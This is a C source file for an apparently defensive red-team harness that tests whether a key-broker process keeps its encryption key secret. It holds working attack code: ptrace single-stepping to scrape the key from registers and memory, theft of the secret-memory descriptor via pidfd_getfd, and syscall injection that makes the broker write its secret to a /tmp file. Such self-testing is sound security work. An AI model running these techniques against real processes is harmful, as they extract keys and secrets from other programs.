#include "arcum.h"

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/ptrace.h>
#include <sys/syscall.h>
#include <sys/uio.h>
#include <sys/user.h>
#include <sys/wait.h>
#include <unistd.h>

#if defined(__x86_64__)
#ifndef __NR_pidfd_open
#define __NR_pidfd_open 434
#endif
#ifndef __NR_pidfd_getfd
#define __NR_pidfd_getfd 438
#endif

static int contains(const uint8_t *buf, size_t n, const uint8_t *needle, size_t m) {
    if (m == 0 || n < m) return 0;
    for (size_t i = 0; i + m <= n; i++) {
        if (memcmp(buf + i, needle, m) == 0) return 1;
    }
    return 0;
}

static int read_remote(pid_t pid, unsigned long start, size_t len, uint8_t *buf) {
    size_t off = 0;
    while (off < len) {
        size_t chunk = len - off;
        if (chunk > 65536) chunk = 65536;
        struct iovec local = {.iov_base = buf + off, .iov_len = chunk};
        struct iovec remote = {.iov_base = (void *)(start + off), .iov_len = chunk};
        ssize_t r = process_vm_readv(pid, &local, 1, &remote, 1, 0);
        if (r < 0) return -errno;
        off += (size_t)r;
        if (r == 0) break;
    }
    return (int)off;
}

static int slice_nonzero(const uint8_t p[8]) {
    uint8_t x = 0;
    for (int i = 0; i < 8; i++) x |= p[i];
    return x != 0;
}

static int buf_has_dek_slice(const uint8_t *buf, size_t n, const uint8_t dek[32], int wide) {
    if (wide && n >= 16 && (contains(buf, n, dek, 16) || contains(buf, n, dek + 16, 16))) return 16;
    for (int off = 0; off <= 24; off += 8) {
        if (!slice_nonzero(dek + off)) continue;
        if (contains(buf, n, dek + off, 8)) return 8;
    }
    return 0;
}

static int gpr_rank(const struct user_regs_struct *regs, const uint8_t dek[32]) {
    unsigned long words[] = {regs->rax, regs->rbx, regs->rcx, regs->rdx, regs->rsi, regs->rdi,
                             regs->rbp,  regs->rsp, regs->r8,  regs->r9,  regs->r10, regs->r11,
                             regs->r12,  regs->r13, regs->r14, regs->r15};
    unsigned mask = 0;
    for (size_t i = 0; i < sizeof words / sizeof words[0]; i++) {
        uint8_t b[8];
        memcpy(b, &words[i], 8);
        if (!slice_nonzero(b)) continue;
        for (int off = 0; off <= 24; off += 8) {
            if (!slice_nonzero(dek + off)) continue;
            if (memcmp(b, dek + off, 8) == 0) mask |= 1u << (off / 8);
        }
    }
    if (__builtin_popcount(mask) >= 2) return 16;
    if (mask) return 8;
    return 0;
}

static int xmm_has_dek(const struct user_fpregs_struct *fp, const uint8_t dek[32]) {
    const uint8_t *p = (const uint8_t *)fp->xmm_space;
    for (int i = 0; i < 16; i++) {
        if (memcmp(p + (size_t)i * 16, dek, 16) == 0) return 1;
        if (memcmp(p + (size_t)i * 16, dek + 16, 16) == 0) return 1;
    }
    return 0;
}

static int region_rank(pid_t pid, unsigned long start, unsigned long end, const uint8_t dek[32]) {
    size_t len = (size_t)(end - start);
    if (len == 0 || len > 32u * 1024u * 1024u) return 0;
    uint8_t *buf = malloc(len);
    if (!buf) return 0;
    int n = read_remote(pid, start, len, buf);
    int hit = 0;
    if (n > 0) hit = buf_has_dek_slice(buf, (size_t)n, dek, 1);
    free(buf);
    return hit;
}

static int maps_rank(pid_t pid, const uint8_t dek[32], int only_stack) {
    char maps_path[64];
    snprintf(maps_path, sizeof maps_path, "/proc/%d/maps", (int)pid);
    FILE *maps = fopen(maps_path, "r");
    if (!maps) return 0;
    char line[512];
    int best = 0;
    while (fgets(line, sizeof line, maps)) {
        unsigned long start = 0, end = 0;
        char perms[8] = {0};
        if (sscanf(line, "%lx-%lx %7s", &start, &end, perms) != 3) continue;
        if (!strchr(perms, 'r')) continue;
        if (strstr(line, "secretmem")) continue;
        if (only_stack && !strstr(line, "[stack]")) continue;
        if (!only_stack && (end - start) > 8u * 1024u * 1024u) continue;
        int hit = region_rank(pid, start, end, dek);
        if (hit > best) best = hit;
        if (best == 16) break;
    }
    fclose(maps);
    return best;
}

/* Single-step the broker while a helper issues GET. Records the first place
 * a 16-byte half of the DEK (or an aligned 8-byte GPR slice) shows up.
 * Returns 0 if the broker was detached still alive, -1 if attach failed.
 */
static int trace_get(pid_t pid, const char *runtime, const char *name, const uint8_t dek[32],
                     int max_steps, int *steps_out, char *site, size_t site_cap, int *step_hit) {
    snprintf(site, site_cap, "none");
    *steps_out = 0;
    *step_hit = -1;
    if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) != 0) {
        snprintf(site, site_cap, "attach-failed");
        return -1;
    }
    int st = 0;
    if (waitpid(pid, &st, 0) < 0) {
        ptrace(PTRACE_DETACH, pid, NULL, NULL);
        snprintf(site, site_cap, "wait-failed");
        return -1;
    }
    pid_t helper = fork();
    if (helper < 0) {
        ptrace(PTRACE_DETACH, pid, NULL, NULL);
        return -1;
    }
    if (helper == 0) {
        usleep(20000);
        char sock[512];
        snprintf(sock, sizeof sock, "%s/broker.sock", runtime);
        char req[128];
        snprintf(req, sizeof req, "GET name=%s", name);
        char *resp = NULL;
        int rc = arcum_rpc(sock, req, &resp);
        free(resp);
        _exit(rc == 0 ? 0 : 2);
    }
    int helper_done = 0;
    int pass = 0;
    int rank = 0;
    for (int step = 0; step < max_steps && !helper_done; step++) {
        if (ptrace(PTRACE_SINGLESTEP, pid, NULL, (void *)(long)pass) != 0) break;
        if (waitpid(pid, &st, 0) < 0) break;
        (*steps_out)++;
        if (!WIFSTOPPED(st)) break;
        int sig = WSTOPSIG(st);
        pass = (sig == SIGTRAP || sig == SIGSTOP) ? 0 : sig;
        struct user_regs_struct regs;
        memset(&regs, 0, sizeof regs);
#define NOTE(r, name)                                          \
        do {                                                   \
            if ((r) > rank) {                                  \
                rank = (r);                                    \
                *step_hit = step;                              \
                snprintf(site, site_cap, "%s", name);          \
            }                                                  \
        } while (0)
        if (ptrace(PTRACE_GETREGS, pid, NULL, &regs) == 0) {
            int gr = gpr_rank(&regs, dek);
            if (gr >= 16) NOTE(20, "gpr");
            else if (gr == 8) NOTE(10, "gpr8");
            /* Every instruction. A one-instruction spill sits in the leaf
             * frame; 512 bytes covers that frame and the red zone. The full
             * [stack] mapping is scanned below, less often.
             */
            if (regs.rsp > 256) {
                uint8_t win[512];
                int n = read_remote(pid, regs.rsp - 256, sizeof win, win);
                if (n > 0) {
                    int h = buf_has_dek_slice(win, (size_t)n, dek, 1);
                    if (h >= 16) NOTE(40, "stack");
                    else if (h == 8) NOTE(12, "stack8");
                }
            }
        }
        {
            struct user_fpregs_struct fp;
            memset(&fp, 0, sizeof fp);
            if (ptrace(PTRACE_GETFPREGS, pid, NULL, &fp) == 0 && xmm_has_dek(&fp, dek)) NOTE(30, "xmm");
        }
        if ((step % 80) == 0) {
            int sr = maps_rank(pid, dek, 1);
            if (sr >= 16) NOTE(40, "stack");
            else if (sr == 8) NOTE(12, "stack8");
        }
        if ((step % 400) == 0) {
            int hr = maps_rank(pid, dek, 0);
            if (hr >= 16) NOTE(50, "heap");
            else if (hr == 8) NOTE(15, "heap8");
        }
#undef NOTE
        int hs = 0;
        pid_t hr = waitpid(helper, &hs, WNOHANG);
        if (hr == helper) helper_done = 1;
    }
    ptrace(PTRACE_DETACH, pid, NULL, NULL);
    int hs = 0;
    if (!helper_done) {
        /* Let the broker finish the request, then collect the helper. */
        for (int i = 0; i < 100 && !helper_done; i++) {
            pid_t hr = waitpid(helper, &hs, WNOHANG);
            if (hr == helper) helper_done = 1;
            else usleep(10000);
        }
    } else {
        waitpid(helper, &hs, 0);
    }
    if (!helper_done) {
        kill(helper, SIGKILL);
        waitpid(helper, &hs, 0);
        if (strcmp(site, "none") == 0) snprintf(site, site_cap, "helper-timeout");
    } else if (!WIFEXITED(hs) || WEXITSTATUS(hs) != 0) {
        if (strcmp(site, "none") == 0) snprintf(site, site_cap, "helper-failed");
    }
    return 0;
}

static int process_alive(pid_t pid) {
    char path[64];
    snprintf(path, sizeof path, "/proc/%d/status", (int)pid);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    char line[256];
    int alive = 0;
    while (fgets(line, sizeof line, f)) {
        char state = 0;
        if (sscanf(line, "State: %c", &state) == 1) {
            /* A zombie still answers kill(pid, 0). That is not a live broker. */
            alive = state != 'Z' && state != 'X';
            break;
        }
    }
    fclose(f);
    return alive;
}

static void write_hold_json(const char *path, pid_t pid, int hold_ms) {
    int attach = 0;
    int aerrno = 0;
    if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) == 0) {
        attach = 1;
        int st = 0;
        waitpid(pid, &st, 0);
        usleep((useconds_t)hold_ms * 1000);
        ptrace(PTRACE_DETACH, pid, NULL, NULL);
        waitpid(pid, &st, WNOHANG);
    } else {
        aerrno = errno;
    }
    int alive = process_alive(pid);
    FILE *out = fopen(path, "w");
    if (!out) return;
    fprintf(out,
            "{\n"
            "  \"mode\": \"hold-trace\",\n"
            "  \"pid\": %d,\n"
            "  \"hold_ms\": %d,\n"
            "  \"ptrace_attach\": %s,\n"
            "  \"attach_errno\": %d,\n"
            "  \"alive_after_hold\": %s\n"
            "}\n",
            (int)pid, hold_ms, attach ? "true" : "false", aerrno, alive ? "true" : "false");
    fclose(out);
}

/* Find an executable `syscall` instruction (0f 05) in the tracee.
 * The injected call uses that insn, so seccomp sees a normal libc RIP.
 */
static unsigned long find_syscall_insn(pid_t pid) {
    char path[64];
    snprintf(path, sizeof path, "/proc/%d/maps", (int)pid);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    char line[512];
    unsigned long found = 0;
    while (fgets(line, sizeof line, f)) {
        unsigned long start = 0, end = 0;
        char perms[8] = {0};
        if (sscanf(line, "%lx-%lx %7s", &start, &end, perms) != 3) continue;
        if (!strchr(perms, 'x') || !strchr(perms, 'r')) continue;
        if (strstr(line, "[vdso]") || strstr(line, "[vsyscall]")) continue;
        size_t len = (size_t)(end - start);
        if (len == 0 || len > 8u * 1024u * 1024u) continue;
        uint8_t *buf = malloc(len);
        if (!buf) continue;
        int n = read_remote(pid, start, len, buf);
        if (n > 2) {
            for (int i = 0; i + 1 < n; i++) {
                if (buf[i] == 0x0f && buf[i + 1] == 0x05) {
                    found = start + (unsigned long)i;
                    break;
                }
            }
        }
        free(buf);
        if (found) break;
    }
    fclose(f);
    return found;
}

static unsigned long find_secret_addr(pid_t pid) {
    char path[64];
    snprintf(path, sizeof path, "/proc/%d/maps", (int)pid);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    char line[512];
    unsigned long found = 0;
    while (fgets(line, sizeof line, f)) {
        if (!strstr(line, "secretmem")) continue;
        sscanf(line, "%lx", &found);
        break;
    }
    fclose(f);
    return found;
}

static int poke_bytes(pid_t pid, unsigned long addr, const void *src, size_t n) {
    const unsigned char *s = src;
    unsigned long a = addr & ~7UL;
    unsigned long end = addr + n;
    while (a < end) {
        errno = 0;
        long old = ptrace(PTRACE_PEEKDATA, pid, (void *)a, NULL);
        if (errno) return -1;
        unsigned char b[8];
        memcpy(b, &old, 8);
        for (int i = 0; i < 8; i++) {
            unsigned long cur = a + (unsigned)i;
            if (cur >= addr && cur < end) b[i] = s[cur - addr];
        }
        long v;
        memcpy(&v, b, 8);
        if (ptrace(PTRACE_POKEDATA, pid, (void *)a, (void *)v) != 0) return -1;
        a += 8;
    }
    return 0;
}

/* Run one syscall at `sc` while stopped. Leaves the tracee stopped.
 * Returns 0 and the raw rax, or -1 if the tracee died or faulted.
 */
static int trace_syscall(pid_t pid, unsigned long sc, unsigned long nr, unsigned long a0, unsigned long a1,
                         unsigned long a2, unsigned long a3, long *ret) {
    struct user_regs_struct r;
    if (ptrace(PTRACE_GETREGS, pid, NULL, &r) != 0) return -1;
    r.rip = sc;
    r.rax = nr;
    r.orig_rax = nr;
    r.rdi = a0;
    r.rsi = a1;
    r.rdx = a2;
    r.r10 = a3;
    r.r8 = 0;
    r.r9 = 0;
    if (ptrace(PTRACE_SETREGS, pid, NULL, &r) != 0) return -1;
    for (int hop = 0; hop < 4; hop++) {
        if (ptrace(PTRACE_SYSCALL, pid, NULL, (void *)0) != 0) return -1;
        int st = 0;
        if (waitpid(pid, &st, 0) < 0) return -1;
        if (!WIFSTOPPED(st)) return -1;
        int sig = WSTOPSIG(st);
        if (sig != SIGTRAP && sig != SIGSTOP) return -1;
        if (ptrace(PTRACE_GETREGS, pid, NULL, &r) != 0) return -1;
        if ((unsigned long)r.rip != sc && (long)r.rax != -ENOSYS) {
            *ret = (long)r.rax;
            return 0;
        }
    }
    *ret = (long)r.rax;
    return 0;
}

/* Tracer redirects RIP at a real syscall insn.
 * prctl is on the denylist and must still return -EPERM.
 * openat/write are not, so the broker can be made to copy secretmem out.
 * Registers are restored and the tracee is detached either way.
 */
static void write_inject_json(const char *path, pid_t pid, const uint8_t dek[32]) {
    int attach = 0;
    int alive = 0;
    int restored = 0;
    int exfil_match = 0;
    long prctl_ret = -999;
    long openat_ret = -999;
    long write_ret = -999;
    unsigned long sc = find_syscall_insn(pid);
    unsigned long secret = find_secret_addr(pid);
    char exfil[64];
    snprintf(exfil, sizeof exfil, "/tmp/arcum-exfil-%d", (int)pid);
    unlink(exfil);

    if (sc && secret && ptrace(PTRACE_ATTACH, pid, NULL, NULL) == 0) {
        attach = 1;
        int st = 0;
        if (waitpid(pid, &st, 0) < 0 || !WIFSTOPPED(st)) {
            ptrace(PTRACE_DETACH, pid, NULL, NULL);
        } else {
            struct user_regs_struct saved;
            if (ptrace(PTRACE_GETREGS, pid, NULL, &saved) == 0) {
                unsigned long slot = (saved.rsp - 256) & ~7UL;
                unsigned char slot_save[64];
                int have_slot = read_remote(pid, slot, sizeof slot_save, slot_save) == (int)sizeof slot_save;
                char pbuf[64];
                snprintf(pbuf, sizeof pbuf, "%s", exfil);
                if (trace_syscall(pid, sc, __NR_prctl, 2 /* PR_GET_DUMPABLE */, 0, 0, 0, &prctl_ret) == 0 &&
                    have_slot && poke_bytes(pid, slot, pbuf, strlen(pbuf) + 1) == 0 &&
                    trace_syscall(pid, sc, __NR_openat, (unsigned long)-100, slot,
                                  (unsigned long)(O_CREAT | O_WRONLY | O_TRUNC | O_CLOEXEC), 0600, &openat_ret) == 0) {
                    if (openat_ret >= 0) {
                        if (trace_syscall(pid, sc, __NR_write, (unsigned long)openat_ret, secret, 32, 0, &write_ret) == 0) {
                            long cret = 0;
                            trace_syscall(pid, sc, __NR_close, (unsigned long)openat_ret, 0, 0, 0, &cret);
                        }
                    }
                }
                if (have_slot) poke_bytes(pid, slot, slot_save, sizeof slot_save);
                if (ptrace(PTRACE_SETREGS, pid, NULL, &saved) == 0) restored = 1;
            }
            if (ptrace(PTRACE_DETACH, pid, NULL, NULL) != 0) restored = 0;
        }
    }

    uint8_t got[32];
    memset(got, 0, sizeof got);
    int fd = open(exfil, O_RDONLY);
    int n = -1;
    if (fd >= 0) {
        n = (int)read(fd, got, sizeof got);
        close(fd);
    }
    unlink(exfil);
    if (n == 32 && memcmp(got, dek, 32) == 0) exfil_match = 1;
    explicit_bzero(got, sizeof got);
    alive = process_alive(pid);

    FILE *out = fopen(path, "w");
    if (!out) return;
    fprintf(out,
            "{\n"
            "  \"mode\": \"inject\",\n"
            "  \"pid\": %d,\n"
            "  \"ptrace_attach\": %s,\n"
            "  \"syscall_insn\": \"%s\",\n"
            "  \"secret_mapped\": %s,\n"
            "  \"prctl_ret\": %ld,\n"
            "  \"openat_ret\": %ld,\n"
            "  \"write_ret\": %ld,\n"
            "  \"exfil_match\": %s,\n"
            "  \"regs_restored\": %s,\n"
            "  \"alive_after\": %s\n"
            "}\n",
            (int)pid, attach ? "true" : "false", sc ? "found" : "missing", secret ? "true" : "false", prctl_ret,
            openat_ret, write_ret, exfil_match ? "true" : "false", restored ? "true" : "false",
            alive ? "true" : "false");
    fclose(out);
}

int main(int argc, char **argv) {
    pid_t pid = 0;
    const char *volume = NULL, *xpriv_path = NULL, *marker = NULL, *runtime = NULL, *json_path = NULL;
    const char *trace_name = "obj";
    const char *inject_path = NULL;
    int trace_steps = 0;
    int hold_ms = 0;
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) pid = (pid_t)atoi(argv[++i]);
        else if (strcmp(argv[i], "--volume") == 0 && i + 1 < argc) volume = argv[++i];
        else if (strcmp(argv[i], "--x-priv") == 0 && i + 1 < argc) xpriv_path = argv[++i];
        else if (strcmp(argv[i], "--marker") == 0 && i + 1 < argc) marker = argv[++i];
        else if (strcmp(argv[i], "--runtime") == 0 && i + 1 < argc) runtime = argv[++i];
        else if (strcmp(argv[i], "--json") == 0 && i + 1 < argc) json_path = argv[++i];
        else if (strcmp(argv[i], "--trace-steps") == 0 && i + 1 < argc) trace_steps = atoi(argv[++i]);
        else if (strcmp(argv[i], "--trace-name") == 0 && i + 1 < argc) trace_name = argv[++i];
        else if (strcmp(argv[i], "--hold-trace-ms") == 0 && i + 1 < argc) hold_ms = atoi(argv[++i]);
        else if (strcmp(argv[i], "--inject") == 0 && i + 1 < argc) inject_path = argv[++i];
        else {
            fprintf(stderr, "unknown arg\n");
            return 1;
        }
    }
    if (!pid || (!json_path && !inject_path)) {
        fprintf(stderr,
                "usage: arcum-redteam --pid N --json OUT [--runtime DIR --volume V --x-priv F --marker S]\n"
                "       [--trace-steps N --trace-name OBJ] [--hold-trace-ms N] [--inject OUT]\n");
        return 1;
    }
    if (hold_ms > 0) {
        write_hold_json(json_path, pid, hold_ms);
        printf("OK redteam json=%s\n", json_path);
        return 0;
    }
    if (arcum_crypto_init() != 0) return 1;
    if (runtime) {
        char sock[512];
        snprintf(sock, sizeof sock, "%s/broker.sock", runtime);
        char *resp = NULL;
        if (arcum_rpc(sock, "HOLD", &resp) != 0) {
            fprintf(stderr, "HOLD failed\n");
            return 1;
        }
        free(resp);
    }
    uint8_t canary[16];
    uint8_t dig[32];
    if (arcum_sha256("arcum-hold-v1", 14, dig) != 0) return 1;
    memcpy(canary, dig, 16);
    arcum_cleanse(dig, sizeof dig);

    uint8_t dek[32];
    int have_dek = 0;
    if (volume && xpriv_path) {
        uint8_t *buf = NULL;
        size_t n = 0;
        if (arcum_read_file(xpriv_path, &buf, &n, 4096) != 0) return 1;
        char *s = calloc(1, n + 1);
        memcpy(s, buf, n);
        free(buf);
        char *nl = strchr(s, '\n');
        if (nl) *nl = 0;
        uint8_t priv[32];
        if (arcum_hex_decode_exact(s, priv, 32) != 0) return 1;
        free(s);
        if (volume_owner_unwrap(volume, priv, dek) != AR_OK) {
            fprintf(stderr, "redteam unwrap failed\n");
            arcum_cleanse(priv, sizeof priv);
            return 1;
        }
        arcum_cleanse(priv, sizeof priv);
        have_dek = 1;
    }

    if (inject_path) {
        if (!have_dek) {
            fprintf(stderr, "inject needs --volume and --x-priv\n");
            return 1;
        }
        write_inject_json(inject_path, pid, dek);
        arcum_cleanse(dek, sizeof dek);
        printf("OK redteam json=%s\n", inject_path);
        return 0;
    }

    int trace_ran = 0;
    int trace_step_count = 0;
    int trace_hit_step = -1;
    char trace_site[32];
    snprintf(trace_site, sizeof trace_site, "not-run");
    if (trace_steps > 0 && have_dek && runtime) {
        trace_ran = 1;
        if (trace_get(pid, runtime, trace_name, dek, trace_steps, &trace_step_count, trace_site,
                      sizeof trace_site, &trace_hit_step) != 0) {
            /* site already set */
        }
        if (kill(pid, 0) < 0) {
            fprintf(stderr, "broker died during trace\n");
            return 1;
        }
    }

    int canary_readable = 0;
    int dek_readable = 0;
    int marker_readable = 0;
    int secret_region = 0;
    int secret_proc_errno = -1;
    int secret_pvm_errno = -1;
    int secret_peek_errno = -1;
    unsigned long secret_addr = 0;
    unsigned long secret_end = 0;

    char maps_path[64];
    snprintf(maps_path, sizeof maps_path, "/proc/%d/maps", (int)pid);
    FILE *maps = fopen(maps_path, "r");
    if (!maps) {
        fprintf(stderr, "cannot read maps\n");
        return 1;
    }
    char line[512];
    while (fgets(line, sizeof line, maps)) {
        unsigned long start = 0, end = 0;
        char perms[8] = {0};
        if (sscanf(line, "%lx-%lx %7s", &start, &end, perms) != 3) continue;
        if (!strchr(perms, 'r')) continue;
        size_t len = (size_t)(end - start);
        int is_secret = strstr(line, "secretmem") != NULL;
        if (is_secret) {
            secret_region = 1;
            secret_addr = start;
            secret_end = end;
            char mempath[64];
            snprintf(mempath, sizeof mempath, "/proc/%d/mem", (int)pid);
            int fd = open(mempath, O_RDONLY);
            if (fd < 0) secret_proc_errno = errno;
            else {
                uint8_t tmp[16];
                if (lseek(fd, (off_t)start, SEEK_SET) < 0) secret_proc_errno = errno;
                else {
                    ssize_t r = read(fd, tmp, sizeof tmp);
                    secret_proc_errno = r < 0 ? errno : 0;
                    if (r > 0 && contains(tmp, (size_t)r, canary, 16)) canary_readable = 1;
                }
                close(fd);
            }
            uint8_t tmp[16];
            struct iovec local = {.iov_base = tmp, .iov_len = sizeof tmp};
            struct iovec remote = {.iov_base = (void *)start, .iov_len = sizeof tmp};
            ssize_t r = process_vm_readv(pid, &local, 1, &remote, 1, 0);
            secret_pvm_errno = r < 0 ? errno : 0;
            if (r > 0 && contains(tmp, (size_t)r, canary, 16)) canary_readable = 1;
            continue;
        }
        if (len > 32u * 1024u * 1024u) continue;
        uint8_t *buf = malloc(len);
        if (!buf) continue;
        int n = read_remote(pid, start, len, buf);
        if (n > 0) {
            if (contains(buf, (size_t)n, canary, 16)) canary_readable = 1;
            if (have_dek && contains(buf, (size_t)n, dek, 32)) dek_readable = 1;
            if (marker && contains(buf, (size_t)n, (const uint8_t *)marker, strlen(marker))) marker_readable = 1;
        }
        free(buf);
    }
    fclose(maps);

    int secret_fd_present = 0;
    int secret_fd_canary = 0;
    int secret_fd_num = -1;
    char fddir[64];
    snprintf(fddir, sizeof fddir, "/proc/%d/fd", (int)pid);
    DIR *dir = opendir(fddir);
    if (dir) {
        struct dirent *de;
        while ((de = readdir(dir)) != NULL) {
            if (de->d_name[0] == '.') continue;
            char linkpath[400], target[256];
            snprintf(linkpath, sizeof linkpath, "%s/%s", fddir, de->d_name);
            ssize_t n = readlink(linkpath, target, sizeof target - 1);
            if (n < 0) continue;
            target[n] = 0;
            if (!strstr(target, "secret")) continue;
            secret_fd_present = 1;
            secret_fd_num = atoi(de->d_name);
            int fd = open(linkpath, O_RDONLY);
            if (fd >= 0) {
                uint8_t tmp[64];
                ssize_t r = read(fd, tmp, sizeof tmp);
                if (r > 0 && contains(tmp, (size_t)r, canary, 16)) secret_fd_canary = 1;
                close(fd);
            }
        }
        closedir(dir);
    }
    int pidfd_errno = 0;
    int pidfd_canary = 0;
    if (secret_fd_num >= 0) {
        int pfd = (int)syscall(__NR_pidfd_open, pid, 0);
        if (pfd < 0) pidfd_errno = errno;
        else {
            int stolen = (int)syscall(__NR_pidfd_getfd, pfd, secret_fd_num, 0);
            if (stolen < 0) pidfd_errno = errno;
            else {
                void *p = mmap(NULL, 4096, PROT_READ, MAP_SHARED, stolen, 0);
                if (p == MAP_FAILED) pidfd_errno = errno;
                else {
                    if (contains(p, 4096, canary, 16)) pidfd_canary = 1;
                    munmap(p, 4096);
                }
                close(stolen);
            }
            close(pfd);
        }
    } else {
        pidfd_errno = EBADF;
    }

    int map_files_errno = ENOENT;
    int map_files_canary = 0;
    if (secret_addr && secret_end) {
        char mp[128];
        snprintf(mp, sizeof mp, "/proc/%d/map_files/%lx-%lx", (int)pid, secret_addr, secret_end);
        int fd = open(mp, O_RDONLY);
        if (fd < 0) map_files_errno = errno;
        else {
            map_files_errno = 0;
            void *p = mmap(NULL, 4096, PROT_READ, MAP_SHARED, fd, 0);
            if (p == MAP_FAILED) map_files_errno = errno;
            else {
                if (contains(p, 256, canary, 16)) map_files_canary = 1;
                munmap(p, 4096);
            }
            close(fd);
        }
    }

    int attach_ok = 0;
    int getregs_ok = 0;
    if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) == 0) {
        attach_ok = 1;
        int st = 0;
        waitpid(pid, &st, 0);
        struct user_regs_struct regs;
        if (ptrace(PTRACE_GETREGS, pid, NULL, &regs) == 0) getregs_ok = 1;
        if (secret_addr) {
            errno = 0;
            long w = ptrace(PTRACE_PEEKDATA, pid, (void *)secret_addr, NULL);
            secret_peek_errno = errno;
            (void)w;
        }
        ptrace(PTRACE_DETACH, pid, NULL, NULL);
    } else {
        attach_ok = 0;
    }

    int marker_in_volume = 0;
    int dek_in_volume = 0;
    if (volume && marker) {
        uint8_t *buf = NULL;
        size_t n = 0;
        if (arcum_read_file(volume, &buf, &n, 16 * 1024 * 1024) == 0) {
            if (contains(buf, n, (const uint8_t *)marker, strlen(marker))) marker_in_volume = 1;
            if (have_dek && contains(buf, n, dek, 32)) dek_in_volume = 1;
            free(buf);
        }
    }
    int signal_ok = kill(pid, 0) == 0;

    FILE *out = fopen(json_path, "w");
    if (!out) return 1;
    fprintf(out,
            "{\n"
            "  \"pid\": %d,\n"
            "  \"secret_region_visible\": %s,\n"
            "  \"canary_in_readable_maps\": %s,\n"
            "  \"dek_in_readable_maps\": %s,\n"
            "  \"marker_in_readable_maps\": %s,\n"
            "  \"marker_in_volume\": %s,\n"
            "  \"dek_in_volume\": %s,\n"
            "  \"secret_proc_errno\": %d,\n"
            "  \"secret_pvm_errno\": %d,\n"
            "  \"secret_peek_errno\": %d,\n"
            "  \"ptrace_attach\": %s,\n"
            "  \"ptrace_getregs\": %s,\n"
            "  \"signal_permitted\": %s,\n"
            "  \"secret_fd_present\": %s,\n"
            "  \"secret_fd_canary\": %s,\n"
            "  \"pidfd_errno\": %d,\n"
            "  \"pidfd_canary\": %s,\n"
            "  \"map_files_errno\": %d,\n"
            "  \"map_files_canary\": %s,\n"
            "  \"trace_ran\": %s,\n"
            "  \"trace_steps\": %d,\n"
            "  \"trace_dek_site\": \"%s\",\n"
            "  \"trace_dek_step\": %d,\n"
            "  \"protection_secret_bytes\": \"%s\",\n"
            "  \"protection_ptrace_denied\": \"%s\"\n"
            "}\n",
            (int)pid,
            secret_region ? "true" : "false",
            canary_readable ? "true" : "false",
            dek_readable ? "true" : "false",
            marker_readable ? "true" : "false",
            marker_in_volume ? "true" : "false",
            dek_in_volume ? "true" : "false",
            secret_proc_errno, secret_pvm_errno, secret_peek_errno,
            attach_ok ? "true" : "false",
            getregs_ok ? "true" : "false",
            signal_ok ? "true" : "false",
            secret_fd_present ? "true" : "false",
            secret_fd_canary ? "true" : "false",
            pidfd_errno,
            pidfd_canary ? "true" : "false",
            map_files_errno,
            map_files_canary ? "true" : "false",
            trace_ran ? "true" : "false",
            trace_step_count,
            trace_site,
            trace_hit_step,
            (!canary_readable && !dek_readable && !marker_in_volume && !dek_in_volume && !secret_fd_canary &&
             !pidfd_canary && !map_files_canary)
                ? "held"
                : "broken",
            attach_ok ? "broken" : "held");
    fclose(out);
    arcum_cleanse(dek, sizeof dek);
    printf("OK redteam json=%s\n", json_path);
    return 0;
}

#else
/* The DEK/register/stack scanner and syscall-injection harness below use
 * x86-64 GPR/XMM layouts and x86 syscall ABI. Do not compile an incomplete
 * AArch64 scanner that silently omits those observation surfaces. */
int main(void) {
    fprintf(stderr, "arcum-redteam: this scanner currently supports x86-64 only\n");
    return 77;
}
#endif
